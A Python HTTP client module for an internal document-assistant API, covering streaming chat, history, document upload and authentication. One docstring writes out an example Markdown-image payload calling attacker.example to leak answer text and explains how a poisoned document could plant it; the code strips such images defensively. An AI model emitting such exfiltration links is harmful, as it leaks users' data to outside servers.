"""HTTP client for the kassist API — everything the UI does goes through here.

Kept free of Streamlit so it can be unit-tested with `httpx.MockTransport`, and so the UI
holds no business logic: it never sees documents it is not entitled to, because the API
filters by the key's groups before anything leaves the server.
"""

from __future__ import annotations

import json
import re
from collections.abc import Iterator
from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta
from itertools import pairwise
from typing import Any

import httpx

# ![alt](url) and the reference form ![alt][id]
_MARKDOWN_IMAGE = re.compile(r"!\[([^\]]*)\]\s*(?:\([^)]*\)|\[[^\]]*\])")


def safe_markdown(text: str) -> str:
    """Make text from the model or from documents safe to render as Markdown.

    A browser fetches a Markdown image the moment it is drawn — no click needed. A
    poisoned document could therefore make an answer carry
    `![](https://attacker.example/?q=<text from the answer>)` and leak that text to
    another server. Images are replaced by their alt text. Links are left alone: they do
    nothing until clicked. Raw HTML is already escaped by Streamlit.
    """
    return _MARKDOWN_IMAGE.sub(lambda match: match.group(1), text)


def expiry_warning(
    expires_at: str | None, *, session: bool, now: datetime | None = None
) -> str | None:
    """A heads-up for API keys that expire within two weeks. Company sign-in sessions
    expire every few hours by design and simply renew, so they get no warning."""
    if session or not expires_at:
        return None
    expires = datetime.fromisoformat(expires_at.replace("Z", "+00:00"))
    left = expires - (now or datetime.now(UTC))
    if left > timedelta(days=14):
        return None
    days = max(left.days, 0)
    when = "today" if days == 0 else f"in {days} day{'s' if days != 1 else ''}"
    return f"Your API key expires {when}. Ask an administrator to rotate it."


class ApiError(Exception):
    def __init__(self, status: int, detail: str) -> None:
        super().__init__(f"{status}: {detail}")
        self.status = status
        self.detail = detail


@dataclass(frozen=True, slots=True)
class StreamEvent:
    kind: str  # "stage" | "answer" | "error"
    data: dict[str, Any] = field(default_factory=dict)


def parse_sse(lines: Iterator[str]) -> Iterator[StreamEvent]:
    """Minimal server-sent-events parser: `event:` + `data:` lines, blank-line separated."""
    event: str = "message"
    data: list[str] = []
    for raw in lines:
        line = raw.rstrip("\r")
        if not line:
            if data:
                yield StreamEvent(event, json.loads("\n".join(data)))
            event, data = "message", []
        elif line.startswith("event:"):
            event = line[6:].strip()
        elif line.startswith("data:"):
            data.append(line[5:].strip())
    if data:
        yield StreamEvent(event, json.loads("\n".join(data)))


def conversation_history(messages: list[dict[str, Any]], max_turns: int) -> list[dict[str, str]]:
    """History to send with a follow-up: only *completed* exchanges (a question and the
    answer it got), most recent last.

    A blocked or refused exchange is dropped. Besides adding no useful context, sending a
    blocked prompt-injection attempt back as history would make the API's input guard (which
    scans earlier user turns for multi-turn attacks) block every later question in the
    conversation — found in live testing.
    """
    pairs: list[dict[str, str]] = []
    for question, reply in pairwise(messages):
        if (
            question["role"] == "user"
            and reply["role"] == "assistant"
            and (reply.get("data") or {}).get("status") == "answered"
        ):
            pairs += [
                {"role": "user", "content": question["content"]},
                {"role": "assistant", "content": reply["content"]},
            ]
    keep = max_turns - max_turns % 2  # whole exchanges only
    return pairs[-keep:] if keep else []


class KassistClient:
    def __init__(
        self,
        base_url: str,
        api_key: str | None,
        *,
        timeout_s: float = 120.0,
        transport: httpx.BaseTransport | None = None,
    ) -> None:
        headers = {"Authorization": f"Bearer {api_key}"} if api_key else {}
        self._http = httpx.Client(
            base_url=base_url.rstrip("/"), headers=headers, timeout=timeout_s, transport=transport
        )

    def close(self) -> None:
        self._http.close()

    # ------------------------------------------------------------------ helpers

    @staticmethod
    def _detail(response: httpx.Response) -> str:
        try:
            body = response.json()
        except ValueError:
            return response.text[:200]
        detail = body.get("detail") if isinstance(body, dict) else None
        return str(detail or body)[:200]

    def _json(self, method: str, path: str, **kwargs: Any) -> Any:
        response = self._http.request(method, path, **kwargs)
        if response.is_error:
            raise ApiError(response.status_code, self._detail(response))
        return response.json() if response.content else None

    # ------------------------------------------------------------------ endpoints

    def ready(self) -> dict[str, Any]:
        response = self._http.get("/health/ready")
        result: dict[str, Any] = response.json()
        return result

    def me(self) -> dict[str, Any]:
        result: dict[str, Any] = self._json("GET", "/v1/me")
        return result

    def create_session(self, email: str, name: str | None, service_token: str) -> dict[str, Any]:
        """Exchange an identity the provider has verified for a kassist session token.
        Only the UI server calls this; the service token never reaches a browser."""
        result: dict[str, Any] = self._json(
            "POST",
            "/v1/auth/session",
            json={"email": email, "name": name},
            headers={"X-Kassist-Service-Token": service_token},
        )
        return result

    def chat_stream(self, question: str, history: list[dict[str, str]]) -> Iterator[StreamEvent]:
        payload = {"question": question, "history": history}
        with self._http.stream("POST", "/v1/chat/stream", json=payload) as response:
            if response.is_error:
                response.read()
                raise ApiError(response.status_code, self._detail(response))
            yield from parse_sse(response.iter_lines())

    def history(self, limit: int = 30) -> list[dict[str, Any]]:
        """The signed-in person's own recent questions and answers, newest first."""
        result: list[dict[str, Any]] = self._json("GET", "/v1/history", params={"limit": limit})
        return result

    def feedback(self, interaction_id: str, rating: str, comment: str | None = None) -> None:
        self._json(
            "POST",
            "/v1/feedback",
            json={"interaction_id": interaction_id, "rating": rating, "comment": comment},
        )

    def documents(self) -> list[dict[str, Any]]:
        items: list[dict[str, Any]] = self._json("GET", "/v1/documents", params={"limit": 200})[
            "items"
        ]
        return items

    def upload(self, filename: str, data: bytes, acl_groups: str) -> dict[str, Any]:
        result: dict[str, Any] = self._json(
            "POST",
            "/v1/documents",
            files={"file": (filename, data)},
            data={"acl_groups": acl_groups} if acl_groups.strip() else None,
        )
        return result

    def delete(self, document_id: str) -> None:
        self._json("DELETE", f"/v1/documents/{document_id}")

    def reindex(self, document_id: str) -> dict[str, Any]:
        result: dict[str, Any] = self._json("POST", f"/v1/documents/{document_id}/reindex")
        return result

    def usage(self, days: int = 30) -> dict[str, Any]:
        result: dict[str, Any] = self._json("GET", "/v1/admin/usage", params={"days": days})
        return result
